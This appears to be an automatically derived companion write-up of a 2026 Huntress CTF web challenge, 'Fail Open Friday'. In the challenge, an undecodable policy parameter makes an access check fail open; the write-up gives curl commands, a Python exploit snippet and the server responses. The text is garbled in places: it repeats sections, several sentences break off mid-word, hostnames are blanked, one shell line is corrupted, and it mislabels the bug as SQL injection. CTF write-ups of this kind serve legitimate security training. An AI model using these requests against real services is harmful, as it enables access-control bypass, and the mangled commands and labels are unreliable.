# Fail Open Friday — Web Exploitation (challenge id web-exploitation-day-24-fail-open-friday)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D7A6214CCE3039A0`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-28/web-day-24-fail-open-friday.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-28/web-day-24-fail-open-friday.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

This is a Web Exploitation challenge. The id carries day-24, but the whole web track was open at once on event Day 28 (2026-10-28) and this is the family we played and solved that morning. There is no downloadable artifact; each started attempt returns one or more live target web sites in targets[] and the proof is read off the running application. (Times and CORRECT strings from each mode's result.json; the +offset from docs/retro/day-28/review.md. The Day 28 retro records "behind the day's first of our own lanes" but no scoreboard first-blood table, so the last column is left blank rather than guessed.)

## Concept

This is a Web Exploitation challenge. The id carries day-24, but the whole web track was open at once on event Day 28 (2026-10-28) and this is the family we played and solved that morning. There is no downloadable artifact; each started attempt returns one or more live target web sites in targets[] and the proof is read off the running application. (Times and CORRECT strings from each mode's result.json; the +offset from docs/retro/day-28/review.md. The Day 28 retro records "behind the day's first of our own lanes" but no scoreboard first-blood table, so the last column is left blank rather than guessed.)

## Objective

Reproduce the documented solution for Fail Open Friday — Web Exploitation (challenge id web-exploitation-day-24-fail-open-friday) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. The task
- Step 1 — read the two self-describing endpoints
- Step 1 — read the two self-describing endpoints (command 2)
- Step 1 — read the two self-describing endpoints (command 3)

## Tools

curl, python, strings, file

## Phases

### analysis: 1. The task

Prompt (identical in all three modes, start.json): The remote policy decoder is part of an access decision. A valid public decision is documented in the application; investigate what happens when that decision cannot be decoded. What is delivered. Nothing to download. The base and Time Trial each return a single live site: The Mastery returns five sites, Target 1..Target 5, each its own subdomain (start.json lists all five). The hostnames are long per-instance hex labels and are variant-specific

Documented artifact:
"targets": [ { "id": "Target 1", "url": "https://.2026.huntress.ctf.games/" } ]

**Expected:** return a single live site: The Mastery returns five sites, Target 1.

### analysis: Step 1 — read the two self-describing endpoints

/api/clues tells you the route to attack and the expected (correct) behaviour. On our base variant it returned (values marked *variant* differ per instance): /api/policy-format documents the "valid public decision": sample_encoded base64url-decodes to {"Scope":"public","Allow":true}. So a well-formed policy is the query parameter policy set to .

```bash
curl -s https:///api/clues | python3 -m json.tool
curl -s https:///api/policy-format | python3 -m json.tool
```

**Expected:** returned (values marked *variant* differ per instance): /api/policy-format documents the "valid public decision": sample_encoded base64url-decodes to {"Scope":"public","Allow":true}.

### analysis: Step 1 — read the two self-describing endpoints (command 2)

/api/clues tells you the route to attack and the expected (correct) behaviour. On our base variant it returned (values marked *variant* differ per instance): /api/policy-format documents the "valid public decision": sample_encoded base64url-decodes to {"Scope":"public","Allow":true}. So a well-formed policy is the query parameter policy set to .

Documented artifact:
{ "feature_route": "/inspect-c5e973",            // *variant*: the route verb and hex change
  "policy_format_route": "/api/policy-format",
  "current_role": "analyst",
  "expected_behavior": "deny access when the policy service is unavailable" }

**Expected:** returned (values marked *variant* differ per instance): /api/policy-format documents the "valid public decision": sample_encoded base64url-decodes to {"Scope":"public","Allow":true}.

### analysis: Step 1 — read the two self-describing endpoints (command 3)

/api/clues tells you the route to attack and the expected (correct) behaviour. On our base variant it returned (values marked *variant* differ per instance): /api/policy-format documents the "valid public decision": sample_encoded base64url-decodes to {"Scope":"public","Allow":true}. So a well-formed policy is the query parameter policy set to .

Documented artifact:
{ "query_parameter": "policy",
  "prefix": "remote:40b12d94f983:",             // *variant*: the 12-hex token changes
  "encoding": "base64url UTF-8 JSON",
  "sample_decision": {"scope":"public","allow":true},
  "sample_encoded": "eyJTY29wZSI6InB1YmxpYyIsIkFsbG93Ijp0cnVlfQ" }

**Expected:** returned (values marked *variant* differ per instance): /api/policy-format documents the "valid public decision": sample_encoded base64url-decodes to {"Scope":"public","Allow":true}.

### analysis: Step 2 — establish the controls

Feed the documented good value and two well-formed privileged values: So when the JSON decodes successfully the check is enforced (public → standard, admin/private → 403). Nothing here yields a proof.

```bash
# valid public decision -> 200, no proof (the control)
curl -s 'https:///inspect-c5e973?policy=remote:40b12d94f983:eyJTY29wZSI6InB1YmxpYyIsIkFsbG93Ijp0cnVlfQ'
#   {"ok":true,"policy":"standard"}

# valid ADMIN / PRIVATE decision -> 403, correctly DENIED
ADMIN=$(python3 -c 'import base64;print(base64.urlsafe_b64encode(b"{\"Scope\":\"admin\",\"Allow\":true}").rstrip(b"=").decode())')
curl -s "https:///inspect-c5e973?policy=remote:40b12d94f983:$ADMIN"
#   403 {"error":"policy_denied"}

# missing / no-prefix policy -> 400
curl -s 'https:///inspect-c5e973'
#   400 remote_policy_required
```

### exploitation: Step 3 — make the decode fail (the bug)

Keep the valid prefix, but put something after the colon that cannot be decoded as base64url-UTF-8-JSON: Any of these returns HTTP 200 with: The proof is the evidence field, read straight off the exploit response — it is self-proving, no probing needed. The prefix with its trailing colon must stay (dropping the colon gives 400 remote_policy_required); only the payload after the final colon has to be undecodable.

```bash
# empty after the prefix colon (simplest, encoding-independent)
curl -s 'https:///inspect-c5e973?policy=remote:40b12d94f983:'
# invalid base64url
curl -s 'https:///inspect-c5e973?policy=remote:40b12d94f983:%40%40%40undecodable%40%40%40'
# valid base64 that isn't JSON, truncated JSON, etc. all work too
```

**Expected:** returns HTTP 200 with: The proof is the evidence field, read straight off the exploit response — it is self-proving, no probing needed.

### exploitation: Step 3 — make the decode fail (the bug) (command 2)

Keep the valid prefix, but put something after the colon that cannot be decoded as base64url-UTF-8-JSON: Any of these returns HTTP 200 with: The proof is the evidence field, read straight off the exploit response — it is self-proving, no probing needed. The prefix with its trailing colon must stay (dropping the colon gives 400 remote_policy_required); only the payload after the final colon has to be undecodable.

Documented artifact:
{ "ok": true,
  "effect": "exceptional_condition_fail_open",
  "evidence": "proof_" }

**Expected:** returns HTTP 200 with: The proof is the evidence field, read straight off the exploit response — it is self-proving, no probing needed.

### exploitation: The agent's exploit — archived Day 28 scratch

The web agent wrote three small manual scripts, now preserved under challenges/_retro/day28-web-scratch/: d28b_recon.py (dump /, /api/clues, /api/policy-format, the feature route), d28b_probe.py (eight policy variations to find which inputs trigger fail-open), and d28b_solve.py. They are forensic release-day scratch, not production solvers: the recon and probe scripts contain live-instance values and execute requests at top level, while the solve script is a standalone answer writer. Durable pro

```python
clues  = json.loads(body(c.get("/api/clues")))
fr     = clues["feature_route"]
pfr    = clues.get("policy_format_route", "/api/policy-format")
fmt    = json.loads(body(c.get(pfr)))
param  = fmt.get("query_parameter", "policy")
prefix = fmt.get("prefix", "")
val    = prefix + "@@@undecodable@@@"             # valid prefix, invalid base64url -> fail open
resp   = body(c.get(fr + "?" + param + "=" + urllib.parse.quote(val, safe="")))
return json.loads(resp).get("evidence") or json.loads(resp).get("proof")
```

### analysis: 7. Reproduce offline

The targets are gone, so the exploit cannot be re-run, but the saved evidence can be inspected and the exact live chain is recorded. Never run tools/run.py (even --offline) in place on a saved attempt — it rewrites files inside the folder. Copy first. Inspect what was recovered and how (no network): Replay/experiment against a *live* instance (if one is ever re-provisioned) — copy the attempt out first, then run the variant-proof solver, which reads the route and prefix from the live target itse

```bash
cd ~/huntress-ctf
V=.venv/bin/python
D=challenges/day-24/web-exploitation-day-24-fail-open-friday

# the task, targets and answer ids
$V -m json.tool "$D/start.json"

# what the shipped hunter did per target (proof found? which wave? how many requests?)
$V - ',r['status']) for r in json.load(open(sys.argv[1]))]" \
  "$D/mastery/web_l1/proof_hunt-proof-$n.json"; done
```

### analysis: 7. Reproduce offline (command 2)

The targets are gone, so the exploit cannot be re-run, but the saved evidence can be inspected and the exact live chain is recorded. Never run tools/run.py (even --offline) in place on a saved attempt — it rewrites files inside the folder. Copy first. Inspect what was recovered and how (no network): Replay/experiment against a *live* instance (if one is ever re-provisioned) — copy the attempt out first, then run the variant-proof solver, which reads the route and prefix from the live target itse

```bash
cp -R "$D" /tmp/fof && \
$V challenges/_retro/day28-web-scratch/d28b_solve.py web-exploitation-day-24-fail-open-friday /tmp/fof /tmp/fof/answers.hand.json
# equivalently by hand:
#   curl -s https:///api/clues            # -> feature_route, policy_format_route
#   curl -s https:///api/policy-format    # -> query_parameter=policy, prefix=remote::
#   curl -s 'https://?policy='   # empty after the colon -> evidence: proof_...
```

## Lessons Learned

- The generic hunter burned its budget on the wrong surface. It probed the feature route as an
- Provisioning, not exploitation, was the long pole. The exploit is three GETs and effectively instant;
- Instances expire. The first helper agent arrived to find the base instance already returning
- A reporting false-negative recurred. docs/retro/day-28/review.md flags stale
- Don't assume a Mastery is homogeneous. The five Mastery targets were five different web classes;

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-28/web-day-24-fail-open-friday.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-28/web-day-24-fail-open-friday.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
